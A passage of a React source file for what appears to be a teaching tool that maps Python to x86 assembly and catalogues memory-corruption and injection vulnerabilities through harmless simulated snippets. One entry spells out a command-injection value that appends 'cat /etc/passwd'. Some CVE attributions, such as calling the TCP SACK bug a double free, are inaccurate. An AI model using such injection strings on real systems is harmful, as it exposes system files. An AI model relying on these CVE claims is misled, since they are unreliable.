import CodeMirror from '@uiw/react-codemirror'
import { python } from '@codemirror/lang-python'
import { oneDark } from '@codemirror/theme-one-dark'
import type { EditorView } from '@codemirror/view'
import { useState, useRef } from 'react'
import { compile, CompileMethod, CompileResponse, GlossaryEntry, LineMapping } from '../api'
import CodePane from '../components/CodePane'
import AsmPane, { AsmLineInfo } from '../components/AsmPane'

// ─── Cost-analysis flag presentation ───────────────────────────────────────
// Backend flags an asm-expensive Python line with one of these keys. The
// marker is the compact glyph shown in the TRACE legend; the label is the
// human-readable name used in tooltips.
const FLAG_MARKER: Record<string, string> = { div: '÷', mul: '×', call: '⤳' }
const FLAG_LABEL: Record<string, string> = {
  div: 'integer division (idiv)',
  mul: 'multiply (imul)',
  call: 'function call',
}

// ─── Instruction-mix presentation ──────────────────────────────────────────
// Backend sorts every mapped x86 instruction into one of these categories so a
// learner can read the *shape* of a line, not just its instruction count. The
// order here is the order they are shown in tooltips and the MIX summary chip.
const CATEGORY_ORDER = ['mem', 'compute', 'branch', 'call', 'stack', 'other'] as const
const CATEGORY_LABEL: Record<string, string> = {
  mem: 'memory',
  compute: 'compute',
  branch: 'branch',
  call: 'call',
  stack: 'stack',
  other: 'other',
}

// Render a category-count map as a compact "mem 6 · compute 1" string in the
// stable CATEGORY_ORDER, skipping categories the backend already omitted.
function formatMix(counts?: Record<string, number>): string {
  if (!counts) return ''
  return CATEGORY_ORDER
    .filter(cat => (counts[cat] ?? 0) > 0)
    .map(cat => `${CATEGORY_LABEL[cat] ?? cat} ${counts[cat]}`)
    .join(' · ')
}

// ─── Register-footprint presentation ────────────────────────────────────────
// Backend reports the canonical 32-bit x86 registers each Python line's asm
// touches, plus a program-wide count of how many instructions reference each.
// This stable order (accumulator-first, frame/stack pointers last) is how the
// registers are shown in the REGS summary chip and per-line tooltips.
const REGISTER_ORDER = ['eax', 'ebx', 'ecx', 'edx', 'esi', 'edi', 'ebp', 'esp', 'eip', 'st'] as const

// Render a register-count map as "eax 12 · edx 3" in REGISTER_ORDER, with any
// unrecognised register names (kept as-is by the backend) appended after.
function formatRegisterTotals(totals?: Record<string, number>): string {
  if (!totals) return ''
  const known = REGISTER_ORDER.filter(r => (totals[r] ?? 0) > 0) as string[]
  const extra = Object.keys(totals)
    .filter(r => !(REGISTER_ORDER as readonly string[]).includes(r) && totals[r] > 0)
    .sort()
  return [...known, ...extra].map(r => `%${r} ${totals[r]}`).join(' · ')
}

// ─── Memory-traffic presentation ────────────────────────────────────────────
// Backend splits each line's data movement into memory reads (loads) and writes
// (stores). At -O0 every variable lives on the stack, so a plain `x += 1` is a
// load → compute → store round-trip; the counts make that stack shuffling
// visible. Rendered "N ld · N st" in the MEM chip and per-line tooltips.
function formatMemory(counts?: Record<string, number>): string {
  if (!counts) return ''
  const parts: string[] = []
  if ((counts.loads ?? 0) > 0) parts.push(`${counts.loads} ld`)
  if ((counts.stores ?? 0) > 0) parts.push(`${counts.stores} st`)
  return parts.join(' · ')
}

// ─── Branch-condition presentation ──────────────────────────────────────────
// Backend classifies each conditional jump by SENSE — signed (jl/jle/jg/jge),
// unsigned (jb/jbe/ja/jae), equality (je/jne), or the unconditional jmp. The
// signed-vs-unsigned split is the one that decides whether a bounds check is
// safe, so it leads the BRANCH chip and per-line tooltips. Rendered
// "2 signed · 1 eq", zero senses omitted (matches the backend map).
const BRANCH_ORDER = ['signed', 'unsigned', 'equality', 'unconditional', 'other'] as const
const BRANCH_LABEL: Record<string, string> = {
  signed: 'signed',
  unsigned: 'unsigned',
  equality: 'eq',
  unconditional: 'uncond',
  other: 'other',
}
function formatBranchSenses(counts?: Record<string, number>): string {
  if (!counts) return ''
  const known = BRANCH_ORDER.filter(s => (counts[s] ?? 0) > 0) as string[]
  const extra = Object.keys(counts)
    .filter(s => !(BRANCH_ORDER as readonly string[]).includes(s) && counts[s] > 0)
    .sort()
  return [...known, ...extra].map(s => `${counts[s]} ${BRANCH_LABEL[s] ?? s}`).join(' · ')
}

// ─── Addressing-mode presentation ───────────────────────────────────────────
// Backend classifies each asm operand by ADDRESSING MODE — immediate constant
// ($5), register-direct (%eax), base+displacement (a stack local, -4(%ebp)),
// scaled base+index (an array element, (%ebp,%eax,4)), segment-relative (the
// stack canary, %gs:20), or a bare direct symbol (.L2). At -O0 `displacement`
// dominates because every local is spilled to the stack; the `indexed` mode is
// the fingerprint of array-element access, so it leads the eye to `xs[i]`, and a
// `segment` operand is the stack protector made visible. Rendered "6 disp · 1
// idx" in the ADDR chip and per-line tooltips, zero modes omitted (matches the
// backend map).
const ADDRESSING_ORDER = ['immediate', 'register', 'displacement', 'indexed', 'segment', 'direct'] as const
const ADDRESSING_LABEL: Record<string, string> = {
  immediate: 'imm',
  register: 'reg',
  displacement: 'disp',
  indexed: 'idx',
  segment: 'seg',
  direct: 'direct',
}
function formatAddressing(counts?: Record<string, number>): string {
  if (!counts) return ''
  const known = ADDRESSING_ORDER.filter(m => (counts[m] ?? 0) > 0) as string[]
  const extra = Object.keys(counts)
    .filter(m => !(ADDRESSING_ORDER as readonly string[]).includes(m) && counts[m] > 0)
    .sort()
  return [...known, ...extra].map(m => `${counts[m]} ${ADDRESSING_LABEL[m] ?? m}`).join(' · ')
}

// ─── EFLAGS-effect presentation ─────────────────────────────────────────────
// Backend sorts each instruction by its EFLAGS role: set-cmp (a dedicated
// cmp/test flag setter), set-alu (arithmetic that sets flags as a side effect),
// or use (a flag consumer — a conditional jump / setcc / cmov). This surfaces
// the invisible producer→consumer link a `jcc` rides on: the flags it reads
// appear in no operand, so reading backward from a jump to the compare that set
// its flags is a core reverse-engineering skill. Rendered "1 cmp · 1 use" in the
// EFLAGS chip and per-line tooltips, zero roles omitted (matches the backend map).
// Labelled EFLAGS (not FLAGS) to stay distinct from the cost pass's per-line
// `flags`/"expensive" set rendered alongside it in the same tooltip.
const FLAG_EFFECT_ORDER = ['set-cmp', 'set-alu', 'use'] as const
const FLAG_EFFECT_LABEL: Record<string, string> = {
  'set-cmp': 'cmp',
  'set-alu': 'alu',
  use: 'use',
}
function formatFlagEffects(counts?: Record<string, number>): string {
  if (!counts) return ''
  const known = FLAG_EFFECT_ORDER.filter(r => (counts[r] ?? 0) > 0) as string[]
  const extra = Object.keys(counts)
    .filter(r => !(FLAG_EFFECT_ORDER as readonly string[]).includes(r) && counts[r] > 0)
    .sort()
  return [...known, ...extra].map(r => `${counts[r]} ${FLAG_EFFECT_LABEL[r] ?? r}`).join(' · ')
}

// ─── Construct presentation ─────────────────────────────────────────────────
// Backend classifies each mapped Python line by the statement it IS (assign /
// for / if / def / return / …), derived from the AST. The value of naming the
// construct is that each kind lowers to a recognisable asm SHAPE — a for is a
// backward conditional jump (the loop back-edge), an if is a forward jump
// around its body (branch-around), a def is a prologue/epilogue — so the label
// points the eye straight at that shape in the ASM pane. Rendered "3 assign · 1
// for · 1 if" in the FORM chip; the per-line tooltip adds the asm-shape hint.
const CONSTRUCT_ORDER = [
  'funcdef', 'classdef', 'assign', 'augassign', 'for', 'while', 'if',
  'call', 'return', 'break', 'continue', 'import', 'expr',
] as const
const CONSTRUCT_LABEL: Record<string, string> = {
  funcdef: 'def', classdef: 'class', assign: 'assign', augassign: 'aug-assign',
  for: 'for', while: 'while', if: 'if', call: 'call', return: 'return',
  break: 'break', continue: 'continue', import: 'import', expr: 'expr',
}
// One-line asm-shape hint per construct — the bridge from the Python keyword to
// the machine code it becomes, tying this pass to the branch-flow / cost passes.
const CONSTRUCT_ASM_HINT: Record<string, string> = {
  funcdef: 'prologue/epilogue — push %ebp … leave; ret',
  classdef: 'struct layout plus its methods',
  assign: 'compute, then store to a stack slot',
  augassign: 'load · compute · store round-trip through one slot',
  for: 'range loop → a backward conditional jump (the loop back-edge)',
  while: 'test, then a backward conditional jump',
  if: 'a forward conditional jump around the body (branch-around)',
  call: 'push args, call, then read the result',
  return: 'load the value into %eax, then leave/ret',
  break: 'an unconditional jump out of the loop',
  continue: 'a jump back to the loop test',
  import: 'a C shim — no code of its own at the use site',
  expr: 'expression evaluated, result discarded',
}
function formatConstructTotals(totals?: Record<string, number>): string {
  if (!totals) return ''
  const known = CONSTRUCT_ORDER.filter(k => (totals[k] ?? 0) > 0) as string[]
  const extra = Object.keys(totals)
    .filter(k => !(CONSTRUCT_ORDER as readonly string[]).includes(k) && totals[k] > 0)
    .sort()
  return [...known, ...extra].map(k => `${totals[k]} ${CONSTRUCT_LABEL[k] ?? k}`).join(' · ')
}

// ─── Cycle-cost presentation ────────────────────────────────────────────────
// Backend weights each instruction by an approximate relative cycle cost
// (divide ~20, multiply/call ~3-4, most staples 1) and sums them per line, so
// the eye is drawn to the genuinely expensive lines rather than the merely long
// ones — instruction count is not cost. Rendered "≈N cyc" in the CYCLES chip
// and per-line tooltips. The estimates are coarse and relative, not cycle-exact.
function formatCycles(cycles?: number): string {
  if (!cycles || cycles <= 0) return ''
  return `≈${cycles} cyc`
}

// ─── Instruction-glossary presentation ─────────────────────────────────────
// The backend returns one entry per distinct mnemonic in the compiled asm.
// Render them, grouped by the same category order as the mix, into a single
// multi-line tooltip so a learner can decode the ASM pane at a glance.
function formatGlossary(entries?: GlossaryEntry[]): string {
  if (!entries || entries.length === 0) return ''
  return entries
    .map(e => `${e.mnemonic}  —  ${e.description}`)
    .join('\n')
}

// ─── Arithmetic strength-hint presentation ─────────────────────────────────
// Backend flags arithmetic whose asm the compiler strength-reduces (a
// power-of-two multiply/divide becomes a shift / bitwise AND) or genuinely
// cannot (a runtime divisor stays a real idiv). The marker is the compact glyph
// shown next to a flagged line in the TRACE legend; the label names the kind in
// tooltips. Order matches the backend's stable kind order.
const HINT_ORDER = ['mul-pow2', 'div-pow2', 'div-var'] as const
const HINT_MARKER: Record<string, string> = {
  'mul-pow2': '≪',   // multiply reduced to a left shift
  'div-pow2': '≫',   // divide reduced to a right shift / AND
  'div-var': '÷',    // a genuine, costly idiv
}
const HINT_LABEL: Record<string, string> = {
  'mul-pow2': 'power-of-two multiply → shift',
  'div-pow2': 'power-of-two divide → shift/AND',
  'div-var': 'runtime divisor → idiv (costly)',
}

// Render a hint-count map as "power-of-two multiply → shift 2 · ..." in the
// stable HINT_ORDER, skipping kinds the backend already omitted.
function formatHintTotals(totals?: Record<string, number>): string {
  if (!totals) return ''
  return HINT_ORDER
    .filter(k => (totals[k] ?? 0) > 0)
    .map(k => `${HINT_LABEL[k] ?? k} ${totals[k]}`)
    .join(' · ')
}

// ─── Integer-overflow risk presentation ───────────────────────────────────
// Backend flags multiplication that can silently overflow the 32-bit C `int`
// the transpiler emits: a runtime × runtime product (mul-overflow) or an
// in-place `*=` accumulator inside a loop (mul-accumulate). The marker is the
// compact glyph shown next to a flagged line in the TRACE legend; the label
// names the kind in tooltips. Order matches the backend's stable kind order.
const OVERFLOW_ORDER = ['mul-overflow', 'mul-accumulate'] as const
const OVERFLOW_MARKER: Record<string, string> = {
  'mul-overflow': '∞',    // unknown × unknown — product can exceed INT_MAX
  'mul-accumulate': '×↻', // accumulator in a loop — overflows fast
}
const OVERFLOW_LABEL: Record<string, string> = {
  'mul-overflow': 'runtime × runtime → 32-bit imul can wrap',
  'mul-accumulate': 'loop `*=` accumulator → overflows fast',
}

// Render a risk-count map as "runtime × runtime → 32-bit imul can wrap 2 · ..."
// in the stable OVERFLOW_ORDER, skipping kinds the backend already omitted.
function formatOverflowTotals(totals?: Record<string, number>): string {
  if (!totals) return ''
  return OVERFLOW_ORDER
    .filter(k => (totals[k] ?? 0) > 0)
    .map(k => `${OVERFLOW_LABEL[k] ?? k} ${totals[k]}`)
    .join(' · ')
}

// ─── Division-by-zero risk presentation ────────────────────────────────────
// Backend flags a divide/remainder that lowers to a single `idiv` which faults
// on a zero divisor: a constant zero (div-zero-const, a guaranteed crash) or a
// runtime divisor that may reach zero (div-by-runtime, CWE-369). Where Python
// raises a catchable ZeroDivisionError, the emitted C `idiv` takes a CPU
// divide-error (#DE) → SIGFPE and the process dies. The marker is the compact
// glyph shown next to a flagged line in the TRACE legend; the label names the
// kind in tooltips. Order matches the backend's stable kind order.
const DIVZERO_ORDER = ['div-zero-const', 'div-by-runtime'] as const
const DIVZERO_MARKER: Record<string, string> = {
  'div-zero-const': '⊘', // constant /0 — a guaranteed SIGFPE
  'div-by-runtime': '÷0?', // runtime divisor — may be zero
}
const DIVZERO_LABEL: Record<string, string> = {
  'div-zero-const': 'constant /0 → guaranteed #DE/SIGFPE crash',
  'div-by-runtime': 'runtime divisor → SIGFPE if ever zero (CWE-369)',
}

// Render a risk-count map as "runtime divisor → SIGFPE if ever zero 2 · ..." in
// the stable DIVZERO_ORDER, skipping kinds the backend already omitted.
function formatDivZeroTotals(totals?: Record<string, number>): string {
  if (!totals) return ''
  return DIVZERO_ORDER
    .filter(k => (totals[k] ?? 0) > 0)
    .map(k => `${DIVZERO_LABEL[k] ?? k} ${totals[k]}`)
    .join(' · ')
}

// ─── Signed floor-division / modulo semantics presentation ─────────────────
// Backend flags a `//` or `%` on a runtime operand whose result diverges from
// the C int division the transpiler emits: Python `//` floors toward −∞ while
// the emitted divide truncates toward zero (floordiv-trunc), and Python `%`
// follows the divisor's sign while C's follows the dividend's (mod-sign). A
// silent WRONG ANSWER for negatives with no error raised — unlike the divzero
// pass's crash. The marker is the compact glyph shown next to a flagged line in
// the TRACE legend; the label names the kind in tooltips. Order matches the
// backend's stable kind order.
const SIGNED_DIVMOD_ORDER = ['floordiv-trunc', 'mod-sign'] as const
const SIGNED_DIVMOD_MARKER: Record<string, string> = {
  'floordiv-trunc': '⌊⌋', // Python floor vs C truncation — diverges for negatives
  'mod-sign': '%±',        // remainder sign: Python divisor vs C dividend
}
const SIGNED_DIVMOD_LABEL: Record<string, string> = {
  'floordiv-trunc': 'Python // floors vs C truncates (negatives differ)',
  'mod-sign': 'Python % sign-of-divisor vs C sign-of-dividend',
}

// Render a divergence-count map as "Python // floors vs C truncates … 2 · …" in
// the stable SIGNED_DIVMOD_ORDER, skipping kinds the backend already omitted.
function formatSignedDivModTotals(totals?: Record<string, number>): string {
  if (!totals) return ''
  return SIGNED_DIVMOD_ORDER
    .filter(k => (totals[k] ?? 0) > 0)
    .map(k => `${SIGNED_DIVMOD_LABEL[k] ?? k} ${totals[k]}`)
    .join(' · ')
}

// ─── Vulnerability catalogue ───────────────────────────────────────────────

interface Vuln {
  id: string
  name: string
  severity: 'CRITICAL' | 'HIGH' | 'MEDIUM'
  category: string
  description: string
  explanation: string
  code: string
  badAsm: { patterns: string[]; description: string }
}

const VULNS: Vuln[] = [
  {
    id: 'stack-bof',
    name: 'STACK BUFFER OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Loop smashes past a fixed stack frame, clobbering the return address.',
    explanation:
      'Classic stack smashing: a fixed-size buffer lives on the stack, but the loop bound comes from ' +
      'attacker-controlled input. Once the write index exceeds the buffer, subsequent iterations overwrite ' +
      'adjacent stack slots — first local variables, then the saved frame pointer, then the return address. ' +
      'The attacker points the return address at shellcode or a ROP gadget. ' +
      'In the assembly, `subq $N, %rsp` allocates a small fixed frame while the loop\'s `cmpl` compares ' +
      'against a much larger bound; the `movl` inside the loop reaches past %rbp once the index exceeds N/4.',
    code:
`# CVE pattern: fixed stack buf[8], loop bound 64 — smashes return addr
def copy_input():
    buf_size = 8
    input_len = 64
    total = 0
    i = 0
    while i < input_len:
        total += i
        if i >= buf_size:
            total += 1
        i += 1
    return total

result = copy_input()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl compares against attacker-controlled bound; movl writes past the allocated stack frame, overwriting saved %rbp then the return address',
    },
  },
  {
    id: 'heap-uaf',
    name: 'HEAP USE-AFTER-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Object fields accessed after the object is freed and its memory reclaimed.',
    explanation:
      'Use-after-free is behind a huge share of browser CVEs (Chrome, Firefox, Safari). ' +
      'The allocator is free to hand the released chunk to a different allocation; ' +
      'if an attacker triggers a heap spray first, they control what bytes now occupy the old slot. ' +
      'The object\'s method dispatch reads a function pointer from the now-attacker-controlled memory, ' +
      'redirecting execution. ' +
      'In the assembly, the struct is zeroed (ptr = 0, size = 0 simulates free), yet the subsequent ' +
      '`movl` still reads from the same stack offset — at runtime that region holds attacker data.',
    code:
`# CVE pattern: object freed (zeroed), dangling field access follows
class Chunk:
    def __init__(self, size):
        self.size = size
        self.data = size * 4
        self.freed = 0

    def read(self):
        result = self.data + self.size
        return result

c = Chunk(64)
c.freed = 1
c.size = 0
c.data = 0
stale = c.read()
print(stale)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl reads from a zeroed (freed) stack slot — at runtime an attacker heap-sprays the freed region so these reads return attacker-controlled bytes',
    },
  },
  {
    id: 'vtable-hijack',
    name: 'VTABLE HIJACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Attacker overwrites a function-pointer field to redirect virtual dispatch.',
    explanation:
      'C++ vtable hijacking is a cornerstone exploit technique. Every polymorphic object holds a pointer ' +
      'to its vtable — a table of function pointers for virtual methods. ' +
      'When a use-after-free or heap overflow lets an attacker write to the object\'s memory layout, ' +
      'they overwrite the vtable pointer (or a specific slot) with an address they control. ' +
      'The next virtual call becomes an indirect jump to attacker-chosen code. ' +
      'In the assembly, `movl` writes 0x41414141 (AAAA) into the handler field, then `imull`/`movl` ' +
      'uses that value directly — an attacker replaces it with a gadget or shellcode address.',
    code:
`# CVE pattern: vtable-style handler pointer overwritten by attacker
class VTable:
    def __init__(self, handler):
        self.handler = handler
        self.refcount = 1
        self.flags = 0

    def dispatch(self):
        result = self.handler * 2
        self.flags += 1
        return result

vt = VTable(4196352)
vt.handler = 1094795585
result = vt.dispatch()
print(result)
`,
    badAsm: {
      patterns: ['imull', 'movl'],
      description: 'movl loads the attacker-overwritten handler value; imull multiplies using it as an operand — in a real vtable hijack this becomes an indirect call to attacker-chosen code',
    },
  },
  {
    id: 'double-free',
    name: 'DOUBLE FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Same memory block freed twice, corrupting allocator metadata.',
    explanation:
      'Double-free corrupts the heap allocator\'s free-list metadata. ' +
      'Modern allocators (ptmalloc, jemalloc) use inline linked-list pointers in freed chunks. ' +
      'Freeing the same chunk twice lets an attacker — who controls a subsequent allocation — ' +
      'overwrite those pointers, turning the next malloc into an arbitrary-write primitive. ' +
      'Exploited in CVE-2019-11477 (Linux TCP SACK), CVE-2022-0185, and many others. ' +
      'The assembly shows free_count incremented twice from the same base address; ' +
      'a real allocator would detect this via its tcache key check and abort, ' +
      'but older versions silently corrupt the bin.',
    code:
`# CVE pattern: free() called twice on the same block
class MemBlock:
    def __init__(self, size):
        self.size = size
        self.ptr = size * 8
        self.free_count = 0

    def free(self):
        self.ptr = 0
        self.free_count += 1

block = MemBlock(32)
block.free()
block.free()
result = block.free_count
print(result)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl increments free_count from the same base address twice; in a real heap this corrupts the allocator\'s tcache bin, turning the next malloc into an arbitrary-write primitive',
    },
  },
  {
    id: 'off-by-one',
    name: 'OFF-BY-ONE OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: '<= instead of < lets the loop write one slot past the buffer end.',
    explanation:
      'Off-by-one overflows are deceptively simple: a single misplaced `<=` makes the loop run one ' +
      'iteration too many, writing exactly one element past the buffer boundary. ' +
      'On the stack this overwrites the low byte of the saved frame pointer (%rbp), ' +
      'which the compiler uses to restore the caller\'s stack frame on return — ' +
      'giving the attacker control of where the caller resumes execution. ' +
      'Exploited in CVE-2021-3156 (sudo heap off-by-one), OpenSSH, and Sendmail. ' +
      'In the assembly, the `cmpl` bound is buf_size (8) but the loop condition uses `<=` so it ' +
      'executes with i=8, writing a 9th element one slot past the 8-element frame.',
    code:
`# CVE pattern: <= instead of < writes one element past the buffer
def copy_buf():
    buf_size = 8
    i = 0
    total = 0
    while i <= buf_size:
        total += i
        if i == buf_size:
            total += 9999
        i += 1
    return total

result = copy_buf()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'jle'],
      description: 'cmpl + jle implements the <= bound — with buf_size=8 the loop runs a 9th iteration, writing one slot past the buffer end and overwriting the low byte of saved %rbp',
    },
  },
  {
    id: 'cmd-injection',
    name: 'COMMAND INJECTION',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'Unsanitized user-controlled value piped into a shell command.',
    explanation:
      'Command injection lets an attacker embed shell metacharacters — ; && | $() — in any field ' +
      'that reaches a shell interpreter. Even a numeric parameter is dangerous if passed through ' +
      'string concatenation: "ping -c 1 " + user_ip becomes "ping -c 1 127.0.0.1; cat /etc/passwd" ' +
      'when the attacker supplies "127.0.0.1; cat /etc/passwd". ' +
      'The assembly shows the user-supplied value loaded via `movl` then added directly into a buffer ' +
      'passed to the output call — no range check or character-filter instructions appear between ' +
      'the load and the `call`. In a real system this buffer feeds system() or execve().',
    code:
`# CVE pattern: user value reaches exec pipeline without validation
class ShellRunner:
    def __init__(self, base_cmd):
        self.base_cmd = base_cmd
        self.user_input = 0
        self.executed = 0

    def set_input(self, val):
        self.user_input = val

    def run(self):
        payload = self.base_cmd + self.user_input
        self.executed += 1
        return payload

runner = ShellRunner(1000)
runner.set_input(1094861636)
result = runner.run()
print(result)
`,
    badAsm: {
      patterns: ['addl', 'call'],
      description: 'addl combines base_cmd with unsanitized user_input; call passes the result to the output function — in a real system this buffer feeds system() or execve() with shell metacharacters intact',
    },
  },
  {
    id: 'type-confusion',
    name: 'TYPE CONFUSION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Object reinterpreted as a different type; fields map to attacker-controlled offsets.',
    explanation:
      'Type confusion vulnerabilities treat memory allocated as one type as if it were a different type. ' +
      'In C++ this commonly happens via incorrect downcasts, union misuse, or corrupted vtable pointers. ' +
      'The attacker arranges for an object of type A to be cast to type B; field offsets differ, ' +
      'so reading "field 0 of B" actually reads an unrelated value from A\'s layout. ' +
      'Exploited extensively in V8 (Chrome JS engine): JIT-compiled code assumes an object\'s type tag ' +
      'is stable, but a side-channel trick changes the tag between the check and the use. ' +
      'In the assembly, two structs share a stack frame; the second struct\'s field reads overlap ' +
      'the first struct\'s data — the `movl` at offset -8(%rbp) reads what was written as a size, ' +
      'not a handler.',
    code:
`# CVE pattern: two structs share memory; field offsets alias
class TypeA:
    def __init__(self, size, data):
        self.size = size
        self.data = data
        self.checksum = size + data

class TypeB:
    def __init__(self, handler, flags):
        self.handler = handler
        self.flags = flags
        self.refcount = 1

a = TypeA(256, 1094795585)
b = TypeB(a.data, a.size)
confused = b.handler + b.flags
print(confused)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl reads b.handler and b.flags from stack offsets that alias TypeA\'s layout — the "handler" field contains a.data (attacker-controlled), not a function pointer from a safe vtable',
    },
  },
  {
    id: 'rop-gadget',
    name: 'ROP CHAIN SETUP',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Stack smash loads attacker addresses into saved registers for a ROP chain.',
    explanation:
      'Return-Oriented Programming (ROP) is the primary code-execution technique on systems with ' +
      'non-executable stack (NX/DEP). Instead of injecting shellcode, the attacker overwrites the ' +
      'stack with a chain of return addresses — each pointing to a short "gadget" (existing code ' +
      'ending in `ret`) that performs one small operation. Chaining gadgets achieves arbitrary computation. ' +
      'The setup stage: a stack overflow writes attacker-chosen values into saved register slots. ' +
      'In the assembly, `movl` stores 0xdeadbeef and 0x400600 into stack slots that the epilogue\'s ' +
      '`popq` will restore into %rbx and %r12 — those registers become the first two gadget addresses ' +
      'once the function returns.',
    code:
`# ROP setup: overflow writes gadget addresses into callee-saved slots
def build_rop_frame():
    saved_rbx = 3735928559
    saved_r12 = 4195840
    saved_r13 = 4196096
    chain_len = 0
    i = 0
    while i < 8:
        if i == 0:
            chain_len = saved_rbx
        elif i == 1:
            chain_len += saved_r12
        elif i == 2:
            chain_len += saved_r13
        i += 1
    return chain_len

payload = build_rop_frame()
print(payload)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl plants gadget addresses (0xdeadbeef, 0x400600) into stack slots; the epilogue\'s pop instructions restore these into callee-saved registers which become the first ROP gadget addresses on return',
    },
  },
  {
    id: 'toctou-race',
    name: 'TOCTOU RACE CONDITION',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Resource state changes between security check and use, bypassing access control.',
    explanation:
      'Time-of-Check Time-of-Use (TOCTOU / CWE-367) is a race condition where the program checks a ' +
      'condition (e.g. file permissions, ownership, credential validity) and then acts on the result, ' +
      'but an attacker modifies the resource in the window between the check and the use. ' +
      'The classic UNIX exploit: a setuid program calls access() to verify a user may read a file, ' +
      'then calls open() — the attacker uses a symlink swap between the two calls to redirect ' +
      'the open to /etc/shadow. Exploited in CVE-2024-7348 (PostgreSQL pg_dump — attacker replaces ' +
      'a relation with a view during the race window to execute arbitrary SQL as a superuser), ' +
      'CVE-2024-50379 (Apache Tomcat — TOCTOU during JSP compilation enables RCE on case-insensitive ' +
      'file systems), and a Docker TOCTOU (CVE-2019-19921) that granted root access to the host filesystem. ' +
      'At Pwn2Own 2023 a TOCTOU bug was used to compromise a Tesla Model 3. ' +
      'In the assembly, the `cmpl` from the check and the `movl` from the use reference the same ' +
      'stack offset, but no lock or atomic operation guards the gap — a concurrent write between ' +
      'the two instructions changes the value the use reads.',
    code:
`# CVE pattern: check-then-use gap lets attacker swap resource
class Resource:
    def __init__(self, owner, perms):
        self.owner = owner
        self.perms = perms
        self.data = 0
        self.modified = 0

    def set_data(self, val):
        self.data = val
        self.modified = 1

class AccessChecker:
    def __init__(self, required_perms):
        self.required_perms = required_perms
        self.check_passed = 0
        self.used = 0

    def check(self, res):
        if res.perms >= self.required_perms:
            self.check_passed = 1
        return self.check_passed

    def use(self, res):
        result = res.data * self.check_passed
        self.used = 1
        return result

res = Resource(1000, 755)
checker = AccessChecker(644)
checker.check(res)
res.data = 3735928559
res.owner = 0
privileged_read = checker.use(res)
print(privileged_read)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks resource.perms but no atomic guard prevents swapping res.data in the race window; movl then reads the now-attacker-controlled value in the use phase — classic check-then-use exploit',
    },
  },
  {
    id: 'integer-overflow',
    name: 'INTEGER OVERFLOW',
    severity: 'CRITICAL',
    category: 'Arithmetic',
    description: 'Signed 32-bit counter wraps negative, bypassing a size-guard and enabling heap underflow.',
    explanation:
      'Integer overflow is deceptively simple: adding 1 to a signed 32-bit maximum (0x7fffffff) ' +
      'wraps around to −2147483648. If the wrapped value is then used as an allocation size or ' +
      'array index, the allocator may receive a tiny (or zero) size while the caller writes a much ' +
      'larger number of bytes — a heap underflow. ' +
      'CVE-2021-3156 (sudo) and CVE-2022-0847 (Dirty Pipe) both involve arithmetic that silently ' +
      'wraps before a bounds check, making the check meaningless. ' +
      'In the assembly, the `addl` instruction sets the OF (overflow) flag when wrapping, but ' +
      'no `jo` branch follows — the wrapped value flows directly into the `cmpl` guard, which ' +
      'passes because −1 < 0 is trivially true in signed comparison.',
    code:
`# CVE pattern: signed 32-bit counter wraps past INT_MAX, bypasses guard
def alloc_buffer():
    INT_MAX = 2147483647
    count = INT_MAX
    extra = 1
    total = count + extra
    guard = 0
    if total > 0:
        guard = total
    else:
        guard = 1
    result = guard * 4
    return result

size = alloc_buffer()
print(size)
`,
    badAsm: {
      patterns: ['addl', 'cmpl'],
      description: 'addl sets the Overflow Flag when INT_MAX+1 wraps to -2147483648; cmpl then compares the wrapped negative value — the guard passes because no `jo` branch follows, letting a tiny allocation proceed with a massive write',
    },
  },
  {
    id: 'format-string',
    name: 'FORMAT STRING',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'User-controlled format string reads arbitrary stack slots via %x/%n specifiers.',
    explanation:
      'Format string vulnerabilities arise when user input is passed directly as the format ' +
      'argument to printf-family functions. The attacker supplies specifiers like %x to read ' +
      'successive stack words, leaking stack canaries, return addresses, and heap pointers — ' +
      'enough to defeat ASLR. Adding %n writes the character count to an attacker-chosen address, ' +
      'turning a read-primitive into an arbitrary write. ' +
      'Classic targets: wu-ftpd (CVE-2000-0573), glibc syslog, and many embedded firmware stacks. ' +
      'In the assembly, the format buffer is loaded via `leaq` and passed as the first argument ' +
      '(%rdi) without any interposing sanitization — the `call` to the output function receives ' +
      'raw user bytes as its format string, and %rsi/%rdx/%rcx are whatever happened to live in ' +
      'those registers, not validated arguments.',
    code:
`# CVE pattern: user string used as format — leaks stack values
class Logger:
    def __init__(self, base):
        self.base = base
        self.leak1 = 0
        self.leak2 = 0
        self.written = 0

    def log(self, user_fmt):
        self.leak1 = self.base + user_fmt
        self.leak2 = self.leak1 * 2
        self.written += 1
        return self.leak2

logger = Logger(134513152)
result = logger.log(1094861636)
print(result)
`,
    badAsm: {
      patterns: ['leaq', 'call', 'addl', 'imull'],
      description: 'leaq loads user_fmt directly into %rdi as the format argument; call passes it to the output function with no sanitization — %rsi/%rdx hold whatever was in those registers, making %x specifiers leak stack data',
    },
  },
  {
    id: 'uninit-memory',
    name: 'UNINITIALIZED MEMORY READ',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Buffer allocated without zeroing leaks stale stack data from prior call frames.',
    explanation:
      'Uninitialized memory reads (CWE-908) occur when a buffer or struct is allocated without being ' +
      'zeroed, leaving residual data from prior stack frames or heap allocations readable by an attacker. ' +
      'A partial fill writes only some fields; the rest retain stale values such as stack canaries, ' +
      'KASLR base pointers, or cryptographic keys from a previous call frame. ' +
      'CVE-2024-50302 (Linux kernel HID core) is a critical real-world example: the HID report buffer ' +
      'was allocated without memset, allowing a crafted USB HID device to leak raw kernel memory. ' +
